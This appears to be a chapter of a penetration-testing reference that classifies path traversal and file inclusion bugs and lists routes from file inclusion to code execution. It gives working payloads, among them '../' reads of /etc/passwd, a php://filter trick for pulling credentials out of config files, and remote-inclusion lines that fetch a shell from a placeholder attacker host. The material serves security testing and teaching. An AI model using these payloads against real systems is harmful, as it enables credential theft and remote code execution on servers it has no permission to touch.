# Types & Variants

Path traversal and file inclusion are one bug family: **user input decides which file
the server opens, and the input is not confined to the intended location.** The
variants below differ by *what the sink does with the resolved path* (read vs execute),
*where the file lives* (local vs remote), and *when the injection fires* (direct vs
second-order). Classify first — it dictates whether you are chasing a secret or an RCE.

Legend: `‹…›` placeholder · `▸` variant · `⚑` gotcha · `★` high-signal.

---

## 1. Directory / path traversal (a.k.a. `../` or dot-dot-slash)

The canonical form: input is concatenated into a filesystem path and you escape the
intended directory with `../` sequences to reach an arbitrary file.

```
GET /loadImage?filename=../../../etc/passwd
```

- **Sink is a *read*** (`readfile`, `fopen`+`fread`, `file_get_contents`,
  `sendfile`, `X-Sendfile`, framework static handlers). You get file *contents* back.
- The intended base dir (`/var/www/images/`) is prepended by the app; you climb out of
  it. Windows uses `..\` equally (`..\..\..\windows\win.ini`).
- ⚑ "Traversal" and "LFI" overlap heavily. In PHP the same param is often used in
  `include()` (→ execution). The *verb of the sink* is what separates them.

## 2. Arbitrary file read / file-download abuse

A dedicated *download*/*export*/*attachment* endpoint (`?file=report.pdf`,
`/download?path=`) that trusts a client-supplied path. Same mechanics as traversal, but
the sink is explicitly built to stream a file, so success is near-silent and
high-impact (reads anything the web user can read).

## 3. Source-code disclosure

A traversal/LFI where the target is *the application's own source* rather than system
files. Two flavours:
- **Read sink returns source verbatim** — just traverse to `index.php`, `config.php`,
  `.env`, `web.config`.
- ⚑ **Execute sink would run the source** (PHP `include`). To get the *source* instead
  of execution, wrap it: `php://filter/convert.base64-encode/resource=config.php`
  returns base64 of the file without executing it (`05`). This is the standard move to
  steal DB creds / `APP_KEY` from an `include`-based LFI.

## 4. Local File Inclusion (LFI)

Input is passed to a **code-inclusion** sink that *interprets* the file:

```php
include($_GET['page'] . '.php');     // ?page=../../../../etc/passwd%00  (legacy)
require($_GET['tpl']);               // ?tpl=php://filter/.../resource=/etc/passwd
```

- Any included file that contains PHP is **executed** in the app's context. Including a
  file *you* control (upload, log, session, `data://`) = RCE.
- Including a pure-data file (`/etc/passwd`) just prints it — still a strong read bug,
  and the launch pad for the LFI→RCE primitives in `05`.
- ⚑ Not PHP-only in spirit: JSP/ASP/`.NET` and template engines (`05`/`02`) have
  analogous include/render sinks, though the wrapper arsenal is PHP-specific.

## 5. Remote File Inclusion (RFI)

The inclusion sink accepts a **URL**, so the file is pulled from a server *you* control
and then executed:

```
?page=http://‹YOUR-HOST›/shell.txt
?page=\\‹YOUR-HOST›\share\shell.php     (Windows UNC, even with url-include off)
```

- PHP requires `allow_url_include=On` (off by default since 5.2) for `http(s)`/`ftp`
  inclusion; `data://` also needs it. RFI is therefore rarer on modern PHP but trivial
  RCE where present. Non-PHP stacks (old JSP, ColdFusion, some SSI) have their own RFI.
- ⚑ A URL-fetching parameter that *doesn't* execute the result is **SSRF**, not RFI —
  still valuable, cross-ref the `ssrf` skill. See `06`.

## 6. LFI → RCE (escalation, not a separate bug)

The high-value outcome: convert a *read/include* into **code execution**. Routes
(full detail in `05`):
- ▸ **PHP filter chain → RCE** (`php://filter` convert.iconv/base64 chains that *build*
  PHP source in memory) — works with the default `allow_url_include=off`.
- ▸ **CVE-2024-2961** — glibc `iconv` out-of-bounds write reached via `convert.iconv`,
  turning a *file-read* primitive into unauthenticated RCE (PHP 7.0–8.3).
- ▸ **Log poisoning** — inject PHP into a log the LFI can read (`access.log`,
  `error.log`, SSH `auth.log`, mail, vsftpd), then include the log.
- ▸ **`/proc/self/environ`**, **`/proc/self/fd/N`** — include process memory/FDs you
  can seed (User-Agent, uploaded temp files).
- ▸ **PHP session poisoning** / **`PHP_SESSION_UPLOAD_PROGRESS`** — write PHP into your
  own session file, then include it.
- ▸ **`data://` / `php://input` / `expect://`** — inline or POST-body code (RFI-ish).
- ▸ **`phar://`** — triggers PHP object *deserialization* on metadata → gadget-chain RCE.
- ▸ **`zip://`** — include PHP from inside an archive you uploaded.

## 7. Second-order / stored path traversal

The malicious path is **stored** on one request (profile avatar filename, import job,
log entry, backup name) and consumed by a *different* code path later — often a
privileged batch job, a report generator, or an admin view. No reflection on the
storing request; the read fires elsewhere. Hunt it the way you hunt second-order SQLi:
plant a traversal-bearing value, then exercise every feature that might render/open it.

## 8. Archive-extraction traversal (zip-slip & friends)

Not a URL param at all: a **malicious archive** whose entry names contain `../` (or
absolute paths, or symlinks) so that extraction *writes* files outside the target dir —
frequently overwriting a startup script, web root file, or `authorized_keys` → RCE.
Affects zip, tar, jar/war, cpio, apk, rar, 7z across many languages. See `02`/`08` and
[Snyk: Zip Slip](https://security.snyk.io/research/zip-slip-vulnerability).

## 9. The null-byte era vs modern

- **Null-byte era (PHP < 5.3.4, 2012):** `%00` truncated the C string, so
  `...passwd%00.php` dropped the forced `.php`. Dead on modern PHP, but **alive** in
  legacy PHP, some Java (`File`/`FileInputStream` historically), Perl/CGI, and anything
  that calls into C without length-aware strings. Always try it.
- **Modern era:** forced extensions are instead shed by **path truncation**, **wrappers
  that end the path** (`php://filter/...resource=X` — the appended suffix is ignored by
  the stream), **`?`/`#` cuts**, or by the sink not appending anything. Encoding and
  non-recursive-strip bypasses (`04`) are the day-to-day tools.

---

## How to tell them apart fast

| Observation | Likely variant | Go to |
|---|---|---|
| File contents returned verbatim | traversal / file read / source disclosure | `04`, `07` |
| `.php` target executes instead of printing | LFI (execute sink) | `05` |
| Accepts `http://` and runs it | RFI | `06` |
| Accepts `http://` but only *fetches* (no exec) | SSRF (not RFI) | `ssrf` skill, `06` |
| No reflection, timing/error differs | blind read (error oracle) | `05`, `08` |
| Path planted now, read later/elsewhere | second-order | `02`, `08` |
| Upload an archive, files land outside target | zip-slip | `02`, `08` |

> Next: `02-injection-points.md` to find *where* these live, then
> `03-techniques-catalog.md` for the enumerated payload techniques.
